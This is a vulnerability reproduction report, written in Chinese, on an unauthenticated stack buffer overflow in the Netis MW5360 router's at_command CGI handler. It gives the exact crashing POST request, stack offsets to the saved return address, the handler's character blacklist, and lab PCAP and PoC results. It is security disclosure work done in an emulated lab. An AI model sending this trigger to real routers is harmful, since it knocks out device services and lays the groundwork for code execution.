# VULN-mw5360-32-stkof-atcommand-sprintf —— Netis MW5360 V1.0.1.7563 atCommand atcommand sprintf 栈缓冲区溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE），`CGI_SET_FUNC_MAP`（0x43b2a0）第 58 项
  `{"at_command", 0x414a0c (atCommand), 0, 0, 0}` —— 由 `skk_set.cgi` 的 `at_command` 字段选中
- 类型：CWE-121 栈缓冲区溢出 —— `atCommand` 把请求字段 `atcommand` 直接 `sprintf` 进
  `$fp+0x30` 的 **0x80 字节栈缓冲**（无长度检查），格式串
  `chat -v -s '' '%s' 'OK' '' >  /dev/%s <  /dev/%s 2>/tmp/atResult` 的固定部分就有 72 字节
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`
  `at_command=1&atcommand=AAAAAAAA…（70 个 A）&app=at&wl_link=0`
  （纯字母数字，不含任何 shell 元字符；该 handler 只黑名单 4 个字节：空格、`|`、`;`、`&`）
- 可观察现象（对照 → 触发）：
  - 对照 1：`atcommand=AT+CPIN?` → HTTP 200 `["SUCCESS"]`，boa.log 无崩溃记录
  - 对照 2（边界）：`atcommand=` 60 个 `A`（格式化后 72+60=132 字节，溢出 0x80 缓冲 4 字节，
    但在保存寄存器之前）→ HTTP 200 `["SUCCESS"]`，无崩溃
  - 触发：`atcommand=` 70 个 `A`（72+70=142 字节，写到 `$fp+0xbd`，覆盖保存的 `$ra` 低 2 字节）
    → HTTP 200 且 **body 为空**（CGI 中途死亡），`/var/log/boa.log` 新增
    `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`；
    之后下一个 skk_set.cgi 请求返回 `["LOCK"]`（`/tmp/lock_all.lock` 残留），
    `boa` 仍存活（`GET /login.html` 200）
- 证据（本目录）：
  - `evidence/VULN-mw5360-32-stkof-atcommand-sprintf.pcap` —— 96 帧真实抓包
    （sha256 `dba901622880d265c11db23c5047a3fe7b0e3541d99449056d69bf10866aeb29`）
  - `poc/vuln-mw5360-32-stkof-atcommand-sprintf.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS …`
  - 本次运行 nonce：`RV-b28f99253380c51c2421e9af`
  - 本报告

CVSS 3.1（按实测：未认证即可触发、单次稳定 SIGSEGV 掉 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（说明：只计“稳定崩溃”的 A:H；溢出可覆盖保存的 `$ra`，未进一步验证代码执行，不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何会话 Cookie：PoC 全程未带 `Cookie`，请求前用 `skk_get.cgi` 的 `routerState` 确认
  `login_flag=0`（未登录态）。
- 不需要非默认配置：容器出厂 MIB 即可。
- 派发链：`skk_set.cgi` → `skk_set`（0x419790）→ `loop_set`（0x4193b4）遍历 `CGI_SET_FUNC_MAP`
  （0x43b2a0，20 字节表项）；第 58 项 `at_command` 的 f1 = `atCommand`（0x414a0c）。`loop_set`
  对每项先 `get_form_value(name)`，非空就调 `f1(params, name)`；因此请求里只要带
  `at_command=…`（`atoi` 结果非 0，`atCommand` 内部 0x414ab0 校验）即进入 handler，
  真正的载荷字段是另一个名字 `atcommand`（0x427964）。
- 黑名单只挡 4 个字节：`0x20`(空格)、`0x7c`(`|`)、`0x3b`(`;`)、`0x26`(`&`)
  （0x414b2c..0x414b98 的逐字节循环）。纯字母数字的 `atcommand` 直接通过并送入 `sprintf`。
- 溢出边界的静态推导 + 实测互证：
  - 缓冲：`$fp+0x30`，`memset(..., 0, 0x80)`（0x414a30..0x414a44）；
  - 保存的 `$s0/$fp/$ra` 在 `$fp+0xb4/0xb8/0xbc` → 距缓冲起点 0x84/0x88/0x8c，即 132/136/140 字节；
  - `sprintf` 输出长度 = 72 + len(atcommand)（固定 58 字节加 2 个 7 字节的设备名
    `ttyUSB0`/`ttyUSB1`）；
  - 60 个 `A` → 132 字节：溢出 4 字节只写进 `$fp+0xb0..0xb3` 的未用槽，未碰保存寄存器，
    handler 正常返回 `["SUCCESS"]`（实测）；
  - 70 个 `A` → 142 字节：写到 `$fp+0xbd`，覆盖 `$ra`（`$fp+0xbc` 起）的低 2 字节，
    函数返回时 `jr $ra` 跳到被改写的地址 → 崩溃（实测）。
- 与已交付条目的关系：
  - 与 VULN-mw5360-04（同一字段的 AT 诊断命令注入，CWE-78）是**不同的根因**：
    VULN-04 靠单引号/换行跳出 `chat … '…'` 的 shell 引号注入命令；本条是**纯字母数字**值
    就能触发的栈溢出（不需要任何 shell 元字符），修法是给 `sprintf` 加长度上限，
    与修 shell 引号转义互不覆盖。
  - 与 skk_set.cgi 其它栈溢出（VULN-06/07/09/22/23 等，别的 handler / 字段）不是同一处：
    本条在 `atCommand` 的 `$fp+0x30` 缓冲。
- 未验证：真实设备、认证态、RCE（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （`docker images` 自发现：按 tag `:1.0.1.7563` 取仓库名；镜像命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563.bin`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器启动：`docker run -itdP --name mw5360_get2_15 "$IMG"`，`docker port mw5360_get2_15 80/tcp`
  得宿主端口 56451（抓包那次 run）；另在 mw5360_get2_16（端口 56452）直接跑过一次 PoC 复核输出。
  镜像名按 `docker images` 自发现。
- 容器内观测（lab 特有）：用 `docker exec mw5360_get2_15 /hostbin/busybox sh -c
  "cat /var/log/boa.log"` 读取 boa 日志里的 segv_handler 行（`skk_set.cgi` 崩溃时由 netis.cgi
  自带的 segv_handler 写入）；真实设备上对应的是内核/进程崩溃日志。PoC 通过 `docker ps` 按端口
  反查容器名，属于 lab 辅助步。

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 segv_handler 行）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E ':1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_get2_15 "$IMG"
PORT=$(docker port mw5360_get2_15 80/tcp | sed 's/.*://')
# 等 curl -s --noproxy '*' -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.html == 200

# 2) 手动跑 PoC（可选；跑完 boa.log 已有 segv_handler 行，需新容器再跑）
python3 poc/vuln-mw5360-32-stkof-atcommand-sprintf.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（新容器）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-32-stkof-atcommand-sprintf.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-32-stkof-atcommand-sprintf \
    --iface lo0 --capture-port $PORT --max-secs 60

# 4) 写报告后，用同一 nonce 复跑（新容器）并回写 MANIFEST
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-32-stkof-atcommand-sprintf.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-32-stkof-atcommand-sprintf \
    --nonce RV-b28f99253380c51c2421e9af --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-32-stkof-atcommand-sprintf.pcap`，96 帧，sha256
  `dba901622880d265c11db23c5047a3fe7b0e3541d99449056d69bf10866aeb29`
- 本次运行 nonce：`RV-b28f99253380c51c2421e9af`（`X-Repro-Nonce` 头，PCAP 原始字节里可检索到，
  帧 5/33/47/61/75/89 六个请求头；repro-verify 已校验）
- 逐流摘要（`tshark -r … -Y http`，帧号 / 相对时间 / 摘要；源 127.0.0.1:51971 → 127.0.0.1:56451）：
  - frame 5 t=0.000: `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState`
    → frame 25 t=0.066: 200（body 开头 `{"login_flag":"0",…`，未登录）
  - frame 34 t=0.073: `POST /cgi-bin/skk_set.cgi`，Content-Length 52：
    `at_command=1&atcommand=AT%2BCPIN%3F&app=at&wl_link=0`（对照）
    → frame 39 t=3.182: 200，body `["SUCCESS"]`（hex 5b2253554343455353225d；3.1 s 为
    handler 的 `sleep(1)` + `system()` 里 chat 的超时）
  - frame 48 t=3.273: `POST /cgi-bin/skk_set.cgi`，Content-Length 100：
    `at_command=1&atcommand=` + 60 个 `A` + `&app=at&wl_link=0`（边界对照）
    → frame 53 t=6.387: 200，body `["SUCCESS"]`（hex 5b2253554343455353225d）
  - frame 62 t=6.453: `POST /cgi-bin/skk_set.cgi`，Content-Length 110：
    `at_command=1&atcommand=` + 70 个 `A` + `&app=at&wl_link=0`（触发）
    → frame 66 t=9.542: 200，**body 为空**（响应头只有 Date/Server/Connection，无 Content-Length）
  - frame 76 t=9.614: `POST /cgi-bin/skk_set.cgi`，Content-Length 42：
    `at_command=1&atcommand=AT&app=at&wl_link=0`（崩溃后）
    → frame 81 t=9.627: 200，body `["LOCK"]`（hex 5b224c4f434b225d）
  - frame 89 t=9.634: `GET /login.html` → frame 91: 200（5107 字节；boa 仍活着）

### 5.2 关键响应 / 日志

PoC 在独立容器 mw5360_get2_16 上直接跑的输出（检查项与抓包 run 同）：

```
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] control: at_command=1 & atcommand=AT+CPIN? -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: short atcommand adds no segv_handler to boa.log: segv_count 0->0
[PASS] boundary: atcommand=60 x 'A' (132 bytes, below saved $ra at offset 140) -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] boundary: 60 x 'A' adds no segv_handler to boa.log: segv_count 0->0
[PASS] trigger: atcommand=70 x 'A' does not return ["SUCCESS"] (CGI dies mid-request): HTTP 200 body=''
[PASS] trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV): segv_count 0->1 tail= 18:59:48 ----------[at_command=1]----------- | ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] post-crash: next skk_set.cgi request returns ["LOCK"]: HTTP 200 body='["LOCK"]'
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS …
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为
`./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（前面是 `----------[at_command=1]-----------` 段头）；
`/tmp/lock_all.lock`（/tmp → /var/tmp）残留 0 字节文件；`boa` 仍在服务。

### 5.3 静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）

- `CGI_SET_FUNC_MAP`（0x43b2a0，20 字节表项）第 58 项：
  `{"at_command" (0x427958), 0x414a0c (atCommand), 0, 0, 0}`。
- `atCommand`（0x414a0c），帧 0xc0：`sw $ra, 0xbc($sp)`（0x414a10）、`sw $fp, 0xb8($sp)`（0x414a14）、
  `sw $s0, 0xb4($sp)`（0x414a18）、`move $fp, $sp`（0x414a1c）：
  - 0x414a30..0x414a44：`memset($fp+0x30, 0, 0x80)`（memset@plt 0x42a230）
  - 0x414a4c：`GetManuFacturers()` → 0 取 `ttyUSB0`（0x427970），1 取 `ttyUSB1`（0x427978）
  - 0x414a64 / 0x414a80：`access("/tmp/atResult", 0)` → 存在则 `remove("/tmp/atResult")`
  - 0x414a94：`get_form_value(params, "at_command")`（0x427958）→ 0x414ab0 `atoi()` → 为 0 则早退
  - 0x414adc：`get_form_value(params, "atcommand")`（0x427964）→ 空则早退
  - 0x414b0c：`SetDevWorkStatus(0, …)`；0x414b18：`sleep(1)`
  - 0x414b2c..0x414bfc：逐字节循环，命中 `0x20/0x7c/0x3b/0x26` 走 0x414b9c 的
    `RunSystemCmd("echo '' > %s &", "/tmp/atResult", …)` 分支（返回 0x7e），否则继续
  - 0x414c70：`sprintf($fp+0x30, fmt@0x427980, atcommand, dev, dev)`，fmt 为
    `chat -v -s '' '%s' 'OK' '' >  /dev/%s <  /dev/%s 2>/tmp/atResult`
  - 0x414c80：`system($fp+0x30)`（system@plt 0x429ca0）
  - 0x414c94：`SetDevWorkStatus(1, …)`；0x414c9c 置返回值 0x7e
  - 0x414ca4..0x414cb8：`lw $ra, 0xbc($sp)` → `lw $fp, 0xb8($sp)` → `lw $s0, 0xb4($sp)` →
    `addiu $sp, 0xc0` → `jr $ra`
- 距离：缓冲起点 `$fp+0x30`，保存 `$ra` 在 `$fp+0xbc` → 0x8c = 140 字节；
  `sprintf` 无长度上限，固定 72 字节，60 个 A 得 132 字节（不碰保存寄存器，实测 `["SUCCESS"]`），
  70 个 A 得 142 字节（覆盖 `$ra` 低 2 字节，实测崩溃）。
- segv_handler：崩溃时写入 `/var/log/boa.log` 的行形如
  `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（与 VULN-mw5360-30 同一套 skk_set 崩溃标记）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv_handler 行 | segv_count=0 |
| 未登录态 | `GET skk_get.cgi?…routerState` | `login_flag=0` | `login_flag=0` |
| 对照 1 | `at_command=1 & atcommand=AT+CPIN?` | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 0→0 |
| 对照 2（边界） | `atcommand=` 60 个 `A` | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 0→0 |
| 触发 | `atcommand=` 70 个 `A` | CGI 崩掉：空 body | 200、空 body |
| 触发证据 | 读 `/var/log/boa.log` | 出现 segv_handler 行 | `./skk_set.cgi(segv_handler+0x40)[0x4071d0]` |
| 崩溃后状态 | 再发 `at_command=1 & atcommand=AT` | `["LOCK"]` | 200 `["LOCK"]` |
| 服务存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「对照（含 60 字节边界对照）不崩 + 触发稳定 SIGSEGV（日志新增 segv_handler 行、
空 body）+ 崩溃后 LOCK 残留 + boa 存活」→ PASS（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **RCE 未验证**：溢出覆盖 `$ra` 低 2 字节后跳到被改写的地址而崩溃；未构造可控跳转，
  不声称 RCE。CVSS 只按 A:H 记 7.5。
- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机上栈布局、
  页属性、看门狗重启未测。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求。
- **阈值只做了 60/70 两个点**：60 字节（132 字节格式化输出）不崩、70 字节（142）崩；
  根据帧布局推算 66 字节左右开始碰到 `$ra` 低字节（`$fp+0xbc` 起），未逐字节标定。
  （`$fp`/`$s0` 在 0x84/0x88 偏移，先于 `$ra` 被覆盖，但返回前只用于 `lw` 恢复，
   真正决定崩溃的是 `jr $ra`。）
- **未测 `atcommand` 里走黑名单分支的路径**：命中 4 个黑名单字节时走 `RunSystemCmd`
  分支（返回 0x7e，不 sprintf），本轮未深挖（VULN-04 已覆盖该注入面）。
- **未测 60 字节以下所有长度的穷举**：只测了 AT+CPIN?（短）与 60 字节两个对照点。
- **未测 device 为 `ttyUSB1` 的 GetManuFacturers 返回分支**：lab 里设备名实际取了哪个未确认，
  两者都是 7 字节，对长度计算无影响。
- **未测并发/重复触发**：单请求触发即可，重复请求受 LOCK 影响。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- 同固件其他交付：`REPORT-VULN-mw5360-04-cmdinj-atcommand.md`（同一 handler 的 shell 命令注入，
  不同根因）、`REPORT-VULN-mw5360-30-stkof-settools-ipaddr.md`（skk_set.cgi 的 setTools 栈溢出）、
  `REPORT-VULN-mw5360-31-stkof-ltesendmsg-sscanf.md`（lte_sendmsg.cgi sscanf 栈溢出）
